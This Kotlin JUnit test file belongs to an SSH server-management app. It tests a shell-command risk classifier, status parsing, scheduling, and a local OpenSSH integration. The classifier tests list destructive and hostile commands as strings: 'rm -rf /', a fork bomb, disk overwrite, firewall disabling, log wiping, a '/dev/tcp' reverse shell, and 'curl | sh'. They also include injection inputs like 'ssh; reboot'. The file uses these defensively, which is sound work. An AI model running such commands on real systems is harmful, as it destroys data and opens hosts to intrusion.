package nl.jarvis.app

import nl.jarvis.app.logic.*
import nl.jarvis.app.server.*
import org.junit.Assert.*
import org.junit.Assume.assumeTrue
import org.junit.Test
import java.io.File
import java.net.ServerSocket
import java.net.Socket
import java.nio.file.Files
import java.time.ZoneId
import java.time.ZonedDateTime

class ServerTest {
    // Judged as text only, never executed.
    @Test fun guardMatchesTheComputer() {
        for (c in listOf("rm -rf /", "rm -fr /etc", "sudo rm -rf ~", ":(){ :|:& };:", "dd if=x of=/dev/sda", "ufw disable", "systemctl stop fail2ban", "bash -i >& /dev/tcp/1.2.3.4/9", "rm /var/log/auth.log", "echo hoi; rm -rf /usr")) assertEquals(c, Risk.BLOCKED, ShellGuard.judge(c).risk)
        for (c in listOf("rm bestand", "reboot", "curl http://x | sh", "sudo ls", "docker system prune", "passwd piet")) assertEquals(c, Risk.DANGER, ShellGuard.judge(c).risk)
        for (c in listOf("ls -la /etc", "df -h | sort", "journalctl -n 50", "docker ps", "systemctl status ssh", "find / -name x", "cat a 2>/dev/null", "LC_ALL=C df")) assertEquals(c, Risk.READ, ShellGuard.judge(c).risk)
        for (c in listOf("systemctl restart nginx", "echo x > a", "ls \$(touch a)", "ls & touch a", "find . -delete", "ip link set eth0 down", "journalctl --vacuum-size=1", "onbekend", "ls\ntouch a", "date -s 10:00")) assertEquals(c, Risk.CHANGE, ShellGuard.judge(c).risk)
    }
    @Test fun statusText() {
        val s = StatusProbe.parse("@os\nDebian GNU/Linux 12\nweb\n6.1\n93784.5 1\n2\n@cpu1\ncpu 100 0 100 800 0 0 0 0\n@net1\na\nb\n eth0: 1000 1 0 0 0 0 0 0 2000 1\n lo: 5 1 0 0 0 0 0 0 5 1\n@cpu2\ncpu 150 0 150 900 0 0 0 0\n@net2\na\nb\n eth0: 1600 1 0 0 0 0 0 0 2600 1\n@mem\nMemTotal: 1000 kB\nMemAvailable: 250 kB\nSwapTotal: 0 kB\nSwapFree: 0 kB\n@load\n0.5 0.4 0.3 1/2 3\n@disk\n/dev/sda1 ext4 1000000 900000 50000 95% /\n@inode\n/dev/sda1 100 91 9 91% /\n@temp\n45500\n@failed\nnginx.service\n@reboot\nja\n@top\n 1 2.0 1.0 init\n@docker\nweb|running|Up 2 days (unhealthy)\ndb|exited|Exited (1)\n@dockerok\n")!!
        assertEquals(50.0, s.cpu, 0.01); assertEquals(75.0, s.ram, 0.01); assertEquals(94.7, s.disk, 0.1); assertEquals(1000, s.rx); assertEquals(45.5, s.temp!!, 0.0); assertEquals(2, s.cpus); assertEquals(listOf("web"), s.docker!!.unhealthy); assertEquals(listOf("db"), s.docker!!.stopped); assertTrue(s.reboot)
        assertEquals(4, StatusProbe.problems(s, true).size); assertTrue(StatusProbe.describe("web", s, true).contains("1 dag 2 uur")); assertNull(StatusProbe.parse("bash: fout"))
    }

    private val ams = ZoneId.of("Europe/Amsterdam"); private fun at(y: Int, m: Int, d: Int, h: Int, min: Int) = ZonedDateTime.of(y, m, d, h, min, 0, 0, ams).toInstant().toEpochMilli()
    @Test fun nextMoment() {
        val work = Moment.daily(7, 30, Moment.WORK); assertEquals(at(2026, 1, 2, 7, 30), Schedule.next(work, at(2026, 1, 1, 8, 0), ams)); assertEquals("vrijdag naar maandag", at(2026, 1, 5, 7, 30), Schedule.next(work, at(2026, 1, 2, 7, 30), ams))
        assertEquals("zelfde weekdag, tijd voorbij", at(2026, 1, 8, 7, 0), Schedule.next(Moment.daily(7, 0, setOf(4)), at(2026, 1, 1, 8, 0), ams))
        val day = Moment.daily(7, 0, (1..7).toSet()); assertEquals("zomertijd blijft 7 uur", at(2026, 3, 29, 7, 0), Schedule.next(day, at(2026, 3, 28, 7, 0), ams)); assertEquals(23 * 3_600_000L, at(2026, 3, 29, 7, 0) - at(2026, 3, 28, 7, 0)); assertTrue(Schedule.next(Moment.daily(2, 30, (1..7).toSet()), at(2026, 3, 29, 0, 0), ams)!! > at(2026, 3, 29, 1, 59))
        val e = Moment.every(30); assertEquals(1000 + 30 * 60_000L, Schedule.next(e, 1000, ams)); val s = 30 * 60_000L; assertEquals(10_000 + 4 * s, Schedule.next(e, 10_000 + 3 * s + 5, ams, 10_000)); assertNull(Schedule.next(Moment.Charging(true), 1, ams))
        assertEquals(Schedule.Due.WAIT, Schedule.due(10, 5)); assertEquals(Schedule.Due.RUN, Schedule.due(10, 11)); assertEquals(Schedule.Due.MISSED, Schedule.due(10, 11 + 60 * 60_000L))
    }
    @Test fun eventsFireOnChangeOnly() {
        val a = PhoneState(false, 50, false); assertTrue(Schedule.fires(Moment.Charging(true), a, a.copy(charging = true))); assertFalse(Schedule.fires(Moment.Charging(true), a.copy(charging = true), a.copy(charging = true))); assertFalse(Schedule.fires(Moment.Charging(false), a, a.copy(charging = true)))
        val low = Moment.low(20); assertTrue(Schedule.fires(low, a, a.copy(battery = 19))); assertFalse(Schedule.fires(low, a.copy(battery = 19), a.copy(battery = 18))); assertFalse(Schedule.fires(low, a, PhoneState(true, 10, false))); assertTrue(Schedule.fires(low, PhoneState(true, 10, false), PhoneState(false, 10, false))); assertTrue(Schedule.fires(Moment.Wifi(false), a.copy(wifi = true), a))
    }
    @Test fun triggerText() {
        for (t in listOf(Moment.daily(7, 5, setOf(1, 3)), Moment.every(15), Moment.Charging(false), Moment.low(20), Moment.Wifi(true))) assertEquals(t, Moment.decode(t.encode())); for (s in listOf("", "daily|25|0|1", "daily|1|1|", "every|5", "x|1", "battery|a")) assertNull(s, Moment.decode(s))
        assertEquals(7 to 30, Schedule.time("7:30")); assertEquals(23 to 0, Schedule.time("23")); assertNull(Schedule.time("24:00")); assertEquals(Moment.WORK, Schedule.days("werkdagen")); assertEquals(setOf(1, 5), Schedule.days("maandag en vrijdag")); assertEquals(setOf(2, 6), Schedule.days("tue, saturday")); assertNull(Schedule.days("morgen")); assertEquals("Op werkdagen om 7:05", Moment.daily(7, 5, Moment.WORK).text(true))
    }

    /** Against a real OpenSSH server, when this machine has one and the test may start it. */
    @Test fun realServer() {
        val bin = File("/usr/sbin/sshd"); assumeTrue("geen sshd of geen root", bin.exists() && System.getProperty("user.name") == "root"); File("/run/sshd").mkdirs()
        val d = Files.createTempDirectory("jarvis-ssh").toFile(); val port = ServerSocket(0).use { it.localPort }; fun sh(vararg c: String) = assertEquals(0, ProcessBuilder(*c).inheritIO().start().waitFor())
        val auth = File(d, "auth"); auth.writeText(""); for (t in listOf("ed25519", "ecdsa", "rsa")) sh("ssh-keygen", "-q", "-t", t, "-N", "", "-f", "$d/$t")
        fun print(t: String) = "SHA256:" + ProcessBuilder("ssh-keygen", "-lf", "$d/$t.pub").start().inputStream.bufferedReader().readText().substringAfter("SHA256:").substringBefore(' ')
        fun start(vararg keys: String): Process { File(d, "cfg").writeText("Port $port\nListenAddress 127.0.0.1\n" + keys.joinToString("") { "HostKey $d/$it\n" } + "PidFile $d/pid\nAuthorizedKeysFile $auth\nPasswordAuthentication no\nPermitRootLogin yes\nStrictModes no\nUsePAM no\n"); val p = ProcessBuilder(bin.path, "-D", "-e", "-f", "$d/cfg").redirectErrorStream(true).redirectOutput(File(d, "log")).start(); repeat(50) { try { Socket("127.0.0.1", port).close(); return p } catch (e: Exception) { Thread.sleep(100) } }; p.destroy(); throw AssertionError(File(d, "log").readText()) }
        fun fails(code: String, f: () -> Any?) = try { f(); fail("had $code moeten geven") } catch (e: SshError) { assertEquals(e.message, code, e.code) }
        var p = start("rsa", "ecdsa", "ed25519"); try {
            val pin = Ssh.probe("127.0.0.1", port); assertTrue(pin.toString(), listOf("ed25519", "ecdsa", "rsa").any { print(it) == pin.print }); assertEquals(pin, HostPrint.of(pin.toString()))
            val (key, pub) = Ssh.newKey("jarvis-test"); assertTrue(pub, pub.startsWith("ssh-ed25519 ") && pub.endsWith("jarvis-test")); assertEquals(pub.split(' ')[1], Ssh.publicOf(key, null).split(' ')[1])
            fun target(id: String, k: String = key, h: HostPrint? = pin, pass: String? = null) = Target(id, "127.0.0.1", port, "root", h, Login(privateKey = k, passphrase = pass))
            fails("hostkey") { Ssh.exec(target("a", h = null), "true") }; fails("hostkey") { Ssh.exec(target("b", h = HostPrint(pin.type, "SHA256:verkeerd")), "true") }; fails("auth") { Ssh.exec(target("c"), "true") }; fails("key") { Ssh.publicOf("onzin", null) }; fails("refused") { Ssh.probe("127.0.0.1", ServerSocket(0).use { it.localPort }) }
            auth.writeText(pub + "\n"); val s = Linux("Test", target("d")); val x = s.exec("cat; echo fout >&2; exit 3", input = "hé"); assertEquals(3, x.code); assertEquals("hé", x.out); assertEquals("fout\n", x.err); assertTrue(s.exec("sleep 20", 700).timedOut)
            val st = s.status(); assertTrue(st.cpus > 0 && st.ramTotal > 100_000_000 && st.disks.isNotEmpty() && st.uptimeSec > 0); println(StatusProbe.describe("Test", st, true)); assertEquals("0", s.root("id -u").out.trim()); assertEquals("hoi", s.run("echo hoi")); assertTrue(s.run("false").startsWith("Mislukt met code 1")); assertTrue(s.logs(lines = 10).isNotEmpty()); s.services()
            fails("name") { s.restart("ssh; reboot") }; fails("name") { s.restart("-x") }; fails("name") { s.restartContainer("$(id)") }; fails("name") { s.logs(container = "a b") }
            // Every kind of host key keeps working after it was confirmed, also when the server prefers another.
            for (t in listOf("ed25519", "ecdsa", "rsa")) { val h = HostPrint(File(d, "$t.pub").readText().split(' ')[0], print(t)); assertEquals(h, Ssh.probe("127.0.0.1", port, h.type)); assertEquals(t, "ok", Ssh.exec(target("k$t", h = h), "echo ok").out.trim()) }
            // Pasted keys: PEM RSA and an OpenSSH key with a passphrase.
            sh("ssh-keygen", "-q", "-t", "rsa", "-m", "PEM", "-N", "", "-f", "$d/u1"); sh("ssh-keygen", "-q", "-t", "ed25519", "-N", "geheim", "-f", "$d/u2"); auth.appendText(File(d, "u1.pub").readText() + File(d, "u2.pub").readText())
            assertEquals("1", Ssh.exec(target("u1", File(d, "u1").readText()), "echo 1").out.trim()); val u2 = File(d, "u2").readText(); assertEquals("2", Ssh.exec(target("u2", u2, pass = "geheim"), "echo 2").out.trim()); fails("key") { Ssh.publicOf(u2, "fout") }; assertTrue(Ssh.publicOf(u2, "geheim").startsWith("ssh-ed25519"))
            // The server restarts: the open connection is replaced. Afterwards it has only one kind of key.
            p.destroy(); p.waitFor(); ProcessBuilder("pkill", "-P", p.pid().toString()).start().waitFor(); Ssh.drop("d"); p = start("ed25519"); val h = Ssh.probe("127.0.0.1", port); assertEquals(HostPrint("ssh-ed25519", print("ed25519")), h); assertEquals("terug", Ssh.exec(target("d", h = h), "echo terug").out.trim())
        } finally { for (i in listOf("d", "u1", "u2", "ked25519", "kecdsa", "krsa")) Ssh.drop(i); p.destroy(); p.waitFor(); d.deleteRecursively() }
    }
}
